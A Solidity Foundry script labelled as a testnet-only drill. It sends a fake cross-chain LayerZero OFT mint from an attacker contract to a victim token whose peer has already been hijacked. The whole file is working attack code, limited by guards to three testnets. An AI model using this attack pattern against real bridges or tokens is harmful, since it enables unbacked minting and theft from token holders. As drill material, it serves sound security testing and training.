// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import {Script, console} from "forge-std/Script.sol";
import {MessagingFee, MessagingReceipt} from "@layerzerolabs/oapp-evm/contracts/oapp/OAppSender.sol";
import {AttackerPeer} from "../src/demo/AttackerPeer.sol";
import {TestnetGuard} from "./TestnetGuard.sol";

/// @title SendFakeMint (DRILL ONLY)
/// @notice Fires one fake OFT mint from `AttackerPeer` to the victim token on the other chain. Testnet only.
/// @dev The victim mints only if its peer for this chain already points at the attacker (the hijack step). Otherwise
///      the message is not executed on the destination; the source tx still succeeds.
///      Required env: ATTACKER, DST_EID, AMOUNT_TOKENS (whole tokens; converted to 6 shared decimals).
///      Optional env: TO (recipient on the victim chain, default the signer), LZ_RECEIVE_GAS (default 200000).
///
///      Usage (dry run, then add --broadcast; on Ethereum Sepolia also --skip-simulation):
///        ATTACKER=0x.. DST_EID=40245 AMOUNT_TOKENS=500000 \
///        forge script script/SendFakeMint.s.sol --rpc-url $ETH_SEPOLIA_RPC_URL --private-key $PRIVATE_KEY
contract SendFakeMint is Script, TestnetGuard {
    /// @dev DemoOFT uses the OFT default of 6 shared decimals.
    uint64 internal constant SHARED_DECIMALS_UNIT = 1e6;
    uint128 internal constant DEFAULT_LZ_RECEIVE_GAS = 200_000;

    error ZeroAmount();
    error AttackerMissing(address attacker);
    error DstEidNotAllowed(uint32 eid);
    error SameChainRoute(uint32 eid);
    error PeerNotSet(uint32 dstEid);
    error NotOwner(address signer, address owner);
    error InsufficientNative(uint256 have, uint256 need);

    /// @notice Script entry point. Reads env, then fires.
    function run() external {
        fire(
            vm.envAddress("ATTACKER"),
            uint32(vm.envUint("DST_EID")),
            vm.envOr("TO", address(0)),
            uint64(vm.envUint("AMOUNT_TOKENS")),
            uint128(vm.envOr("LZ_RECEIVE_GAS", uint256(DEFAULT_LZ_RECEIVE_GAS)))
        );
    }

    /// @notice Quotes the fee, then sends one fake mint of `amountTokens` to `to` on `dstEid`.
    /// @param attacker AttackerPeer on this chain. The signer must own it.
    /// @param dstEid LayerZero EID of the victim's chain.
    /// @param to Recipient on the victim's chain. The zero address means the signer.
    /// @param amountTokens Whole tokens to mint on the victim's chain.
    /// @param lzReceiveGas Gas for the victim's `lzReceive`.
    function fire(address attacker, uint32 dstEid, address to, uint64 amountTokens, uint128 lzReceiveGas) public {
        if (amountTokens == 0) revert ZeroAmount();
        uint32 localEid = _expectedEid(block.chainid);
        if (attacker.code.length == 0) revert AttackerMissing(attacker);
        if (dstEid == localEid) revert SameChainRoute(dstEid);
        if (dstEid != BASE_SEPOLIA_EID && dstEid != ETHEREUM_SEPOLIA_EID && dstEid != UNICHAIN_SEPOLIA_EID) {
            revert DstEidNotAllowed(dstEid);
        }
        AttackerPeer peer = AttackerPeer(attacker);
        if (peer.peers(dstEid) == bytes32(0)) revert PeerNotSet(dstEid);

        uint64 amountShared = amountTokens * SHARED_DECIMALS_UNIT;

        vm.startBroadcast();
        (, address signer,) = vm.readCallers();
        if (peer.owner() != signer) revert NotOwner(signer, peer.owner());
        address recipient = to == address(0) ? signer : to;
        MessagingFee memory fee = peer.quoteFakeMint(dstEid, recipient, amountShared, lzReceiveGas);
        if (signer.balance < fee.nativeFee) revert InsufficientNative(signer.balance, fee.nativeFee);
        MessagingReceipt memory receipt =
            peer.sendFakeMint{value: fee.nativeFee}(dstEid, recipient, amountShared, lzReceiveGas);
        vm.stopBroadcast();

        console.log("DRILL: fake mint sent. Chain ID:", block.chainid);
        console.log("AttackerPeer:", attacker);
        console.log("Destination EID:", dstEid);
        console.log("Recipient:", recipient);
        console.log("Amount (shared decimals):", uint256(amountShared));
        console.log("LayerZero fee (wei):", fee.nativeFee);
        console.log("GUID:");
        console.logBytes32(receipt.guid);
    }
}
